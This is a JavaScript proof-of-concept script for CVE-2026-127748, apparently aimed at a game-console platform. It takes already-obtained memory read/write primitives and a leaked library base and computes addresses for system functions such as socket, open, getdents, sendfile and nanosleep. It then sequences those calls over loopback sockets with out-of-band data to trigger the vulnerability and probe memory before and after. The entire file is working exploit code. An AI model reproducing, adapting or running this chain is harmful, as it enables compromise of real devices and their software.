// Full CVE-2026-127748 attempt using an app-dir file as the sendfile source.
// fds: srv=5, cli=8, first openable app file=9, appdir listing fd=10.
function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const fill = (p, n, seed) => { for (let i = 0; i < n; i++) write8(p + i, (i + seed) & 0xff); };
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const pbuf = malloc(0x100); for (let i = 0; i < 0x100; i++) write8(pbuf + i, 0);
  const plen = malloc(8); write64(plen, 0x100);
  const before = malloc(0x1000), after = malloc(0x1000);
  const dbuf = malloc(0x1000), stbuf = malloc(0x100);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2); write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16); for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const filler = malloc(0x100); fill(filler, 0x100, 0x42);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const ts = malloc(16); write64(ts, 0); write64(ts + 8, 100000000);

  const rndpath = S(0x1c200);
  const socket = S(0x1bb10), bind = S(0x1d210), listen = S(0x1b710), getsockname = S(0x1d3f0);
  const connect = S(0x1cbe0), open = S(0x1bed0), getdents = S(0x1d550), fstat = S(0x1d760);
  const read = S(0x1b8d0), lseek = S(0x1cf50), sendto = S(0x1d970), sendfile = S(0x1da50), nanosleep = S(0x1d150);

  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 8; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };
  globalThis.PROBE_OUTPUTS = [
    { tag: 'path', addr: pbuf, length: 64 },
    ...windows('dir', dbuf),
    { tag: 'st9', addr: stbuf, length: 64 },
    { tag: 'before', addr: before, length: 64 },
    { tag: 'after0', addr: after, length: 64 },
    { tag: 'after1', addr: after + 0x3c0, length: 64 },
    { tag: 'after2', addr: after + 0x3e0, length: 64 },
    { tag: 'after3', addr: after + 0x3e8, length: 64 },
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  const base = '/RY4BD8rpuW/common/';
  return [
    { address: rndpath, args: [0, pbuf, plen], tag: 'randomized_path' },
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    // first successful open gets fd 9
    { address: open, args: [str(base + 'param.json'), 0, 0], tag: 'f_param' },
    { address: open, args: [str(base + 'index.html'), 0, 0], tag: 'f_index' },
    { address: open, args: [str(base + 'config.json'), 0, 0], tag: 'f_config' },
    { address: open, args: [str(base + 'app.pkg'), 0, 0], tag: 'f_pkg' },
    { address: open, args: [str(base + 'eboot.bin'), 0, 0], tag: 'f_eboot' },
    // appdir listing consumes the next fd (10 if a file opened, else 9)
    { address: open, args: [str('/RY4BD8rpuW/common'), 0, 0], tag: 'o_common' },
    { address: getdents, args: [10, dbuf, 0x1000], tag: 'gd_common' },
    { address: fstat, args: [9, stbuf], tag: 'fstat9' },
    { address: lseek, args: [9, 0, 0], tag: 'lseek0' },
    { address: read, args: [9, before, 0x1000], tag: 'read_before' },
    { address: sendfile, args: [9, 8, 0, 1000, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: sendto, args: [8, filler, 0x100, 0, 0, 0], tag: 'send_fill' },
    { address: nanosleep, args: [ts, 0], tag: 'sleep_100ms' },
    { address: lseek, args: [9, 0, 0], tag: 'lseek1' },
    { address: read, args: [9, after, 0x1000], tag: 'read_after' },
  ];
}
